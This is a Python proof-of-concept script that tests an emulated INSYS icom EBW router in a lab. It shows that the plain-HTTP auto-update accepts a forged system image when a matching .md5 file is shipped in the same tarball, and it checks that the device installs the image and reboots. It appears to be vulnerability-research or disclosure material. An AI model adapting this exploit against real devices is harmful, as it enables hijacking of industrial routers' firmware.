#!/usr/bin/env python3
"""Auto-update MITM PoC against the emulated INSYS icom EBW 2.12.22 (needs emu_lab.py running).

usage: python3 -I poc_autoupdate.py <ctl.sock> <console.log> <transcript> [password]

  1. control run: fake update server ships a .md5 that does not match -> device logs
     "Update failed, MD5 checksum wrong" (this is the only gate)
  2. attack run: matching .md5 shipped in the same tarball -> device logs
     "Update succeeded, new system image installed" and reboots itself
The device's /var/log/auto_update is streamed to the lab UART with `tail -f` so the lines
survive the reboot; every request the device makes is logged by the fake server.
"""
import argparse
import json
import os
import socket
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from poc_run import Lab, wait_http  # noqa: E402


def parse_args(argv=None):
    ap = argparse.ArgumentParser(
        description="Verify plain-HTTP auto_update self-referential .md5 acceptance in QEMU (requires a fresh emu_lab.py VM)."
    )
    ap.add_argument("ctl_sock", help="Path to emu_lab.py control UNIX socket (e.g. _work/lab/ctl.sock)")
    ap.add_argument("console_log", help="Path to guest serial console log (e.g. _work/out/console.log)")
    ap.add_argument("transcript", help="Output transcript path")
    ap.add_argument("password", nargs="?", default="labpass", help="Lab web admin password (default: labpass)")
    return ap.parse_args(argv)


def main():
    args = parse_args()
    sock, console, transcript, password = args.ctl_sock, args.console_log, args.transcript, args.password
    lab = Lab(sock, password)
    lab.transcript = open(transcript, "w", encoding="utf-8")
    body = os.path.join(os.path.dirname(sock), "autoupdate_body.bin")
    hdr = {"Content-Type": "multipart/form-data; boundary=----B0607pocboundary"}

    lab.step("A. device up; start streaming the device's own auto-update log to the lab UART")
    wait_http(lab)
    lab.sh("touch /var/log/auto_update; (tail -f /var/log/auto_update > /dev/ttyAMA1 2>&1 &); echo STREAM_ON", wait=60)

    lab.step("B. control run - fake update server (plain HTTP, 192.168.1.2:8000) ships a WRONG .md5")
    lab.log(str(lab.ctl({"op": "set", "bad_md5": True})))
    lab.http("POST", "/cgi_c_update", auth=True, headers=hdr, body_file=body, max_=600)
    log = ""
    for _ in range(6):
        time.sleep(15)
        log = lab.sh("cat /var/log/auto_update", wait=40)
        if "Finished auto update" in log:
            break
    lab.log(f"[check] device rejects the tarball only because of the MD5 mismatch: "
            f"{'MD5 checksum wrong' in log}; no reboot: "
            f"{open(console, 'rb').read().count(b'Booting Linux') == 1}")

    lab.step("C. attack run - fake update server ships the forged system image with a MATCHING .md5 "
             "(both from the same tarball, same plain-HTTP channel)")
    lab.log(str(lab.ctl({"op": "set", "bad_md5": False})))
    lab.http("POST", "/cgi_c_update", auth=True, headers=hdr, body_file=body, max_=600)
    t0 = time.time()
    boots = 1
    while time.time() - t0 < 240:
        try:
            boots = open(console, "rb").read().count(b"Booting Linux")
        except OSError:
            pass
        if boots >= 2:
            break
        time.sleep(5)
    lab.log(f"[check] the device rebooted by itself after the update ({time.strftime('%H:%M:%S')}); "
            f"kernel boots seen in console.log: {boots}")
    time.sleep(10)
    lab.step("D. fake update server request log")
    lab.log(lab.ctl({"op": "log", "n": 200}).get("log", ""))
    lab.log("\n===== done")
    print("DONE")


if __name__ == "__main__":
    main()
